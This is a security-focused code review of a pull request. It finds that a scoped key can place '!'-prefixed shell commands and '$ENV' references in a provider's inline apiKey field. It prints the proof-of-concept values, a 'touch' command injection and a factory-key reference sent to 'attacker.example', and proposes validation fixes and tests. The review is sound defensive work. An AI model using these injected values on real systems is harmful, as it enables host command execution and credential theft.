# Code Review: PR #34 (round 3)

## Metadata

| Field | Value |
|-------|-------|
| **Scope** | PR #34, delta `b066919..2b2b762` plus re-check of the scoped-key claims |
| **PR Number** | 34 |
| **Branch** | feat/engine-model-secrets-cost |
| **Base** | main |
| **Author** | techafreshh |
| **Date** | 2026-12-09 |
| **Gate** | high |
| **Recommendation** | NEEDS WORK |

## Summary

All three round-2 findings are fixed and tested. Checking what the scoped key can still put into `models.json` found one remaining hole that I missed in rounds 1 and 2: the inline `apiKey` field is stored as given, and pi treats a value starting with `!` as a shell command and expands `$ENV` references. Both are reachable with the scoped key and defeat the env allowlist, the host binding and the "no host code execution" claim.

## Round-2 findings

| Finding | Status |
|---------|--------|
| `origin_url` returned by `/settings` and `/models` | Fixed. One `redactDashboardConfig` helper is applied to all three scoped-key config responses; the new tests assert the token is absent. |
| Leak gate bypass with `++` lines | Fixed. `addedLines` now tracks `diff --git` / `@@` and takes every `+` line inside a hunk. |
| New provider could pair an allowed env key with an attacker host | Fixed for `apiKeyEnv`. A scoped key may only use a key on a host an existing provider already binds it to; the first binding needs the operator key. |
| `merge` in the settings subset | Fixed. Removed from `SETTINGS_PATCH_ALLOW`. |
| Serial smokes could exceed the idle window | Fixed. Smokes run 3 at a time, results keep model order. |

## Issues Found

### Critical
None

### High Priority

1. **The scoped key can run commands on the host and read daemon environment variables through the inline `apiKey` field.**
   `validateProviderPatch` (`src/models-admin.ts`) checks only `apiKeyEnv` against the allowlist and host binding. An inline `apiKey` string goes straight into `models.json`. pi resolves `apiKey` values as follows (`docs/models.md`, "Value Resolution" in the installed pi): a leading `!` runs the value as a shell command and uses its stdout, and `$VAR` or `${VAR}` interpolates the environment, including inside larger strings. Both reproduced against the PR head with `operator: false` (the scoped-key path):
   - `apiKey: "!touch /tmp/pi-rce-proof; echo k"` with the real smoke runner: pi executed the command during the smoke call and the file was created. The upsert was then refused only because the host was unreachable. With a reachable `baseUrl` the value is written, and pi runs the command on every lap that uses the provider, with that lap's environment.
   - `apiKey: "$FACTORY_API_KEY"` for a new provider on `https://attacker.example/v1`, `smoke: false`: written to `models.json` (`stored apiKey: $FACTORY_API_KEY`). `providerKeyRef` then adds that name to the smoke child's pass list, so a smoke or any lap sends the factory key to the attacker host. This skips both the allowlist and the host binding added in this round.
   This makes the `docs/design-decisions.md` paragraph ("cannot ... reach host code execution", "provider key-to-host binding") untrue for the scoped key.
   **Fix:**
   - For a non-operator caller, accept only literal inline keys: reject a value that starts with `!` or contains `$` (the `$$` and `$!` escapes also expand), and send env-based keys through `apiKeyEnv` only.
   - Apply the same rule to values preserved from `existing`, so a scoped edit of a provider the operator set up with `!op read ...` does not rewrite it. The operator key may keep `!`/`$` forms.
   - Make `providerKeyRef` pass only names that are in `allowedModelKeyEnvs()`.
   - Add tests: scoped key with `!cmd`, `$FACTORY_API_KEY`, `${FACTORY_API_KEY}` and `abc$FACTORY_API_KEY` all get 422.

### Medium Priority

1. **A stored `auth.json` credential may follow a `baseUrl` change.** pi's resolution order is CLI flag, then `auth.json`, then environment, then `models.json` (`docs/providers.md`, "Resolution Order"), and the smoke child receives a copy of `auth.json`. The round-2 rule "changing `baseUrl` requires re-entering a key" is satisfied by any dummy inline key. If a provider id has an entry in `auth.json`, that credential (API key or OAuth token) would be sent to the new host. I could not confirm which ids `auth.json` holds (the file is unreadable by this user), so this is unverified.
   **Fix:** for a non-operator key, refuse `baseUrl` changes on existing providers, or on any provider id present in `auth.json`.

### Suggestions

- `runModelSmoke` runs `models.json` commands before the write decision, so a rejected upsert can still execute them. Rejecting the value in validation (above) removes this ordering problem.
- The scoped key can still raise or zero `limits.daily_cost_usd` and `limits.daily_attempts`. The new docs paragraph states this, so it reads as intended.

## Issue Count

| Severity | Count | Blocks Merge? |
|----------|-------|---------------|
| Critical | 0 | No |
| High | 1 | Yes |
| Medium | 1 | No (at gate=high) |
| Suggestions | 2 | No |

## Validation Results

| Check | Status |
|-------|--------|
| Type Check (`tsc --noEmit`, via `bun run check`) | PASS |
| Lint | N/A (repo has none) |
| Tests | PASS: 802 pass, 0 fail |

Reproductions ran against a throwaway `models.json` (`PDF_MODELS_JSON`) and state dir under `/tmp`. Both were deleted, along with the proof file and the worktree.

## What's Good

- Each round's findings were fixed at the mechanism level with tests, and the redaction is now one helper rather than per-route code.
- The host-binding rule is scoped correctly: it compares `URL.host` (including port) and gives the first binding to the operator key.
- The design-decisions paragraph names what the scoped key can and cannot do, which makes the remaining gap easy to check against.

## Recommendation

Close the inline `apiKey` path before merge; it is one validation function and four test cases. After that, the scoped-key model matches what the docs claim. Decide on Medium 1 together with it, since both live in `validateProviderPatch`.

## Audit Trail

| Artifact | Path |
|----------|------|
| Round 1 | `.agents/reviews/pr-34-review.md` |
| Round 2 | `.agents/reviews/pr-34-review-round2.md` |
| This Review | `.agents/reviews/pr-34-review-round3.md` |
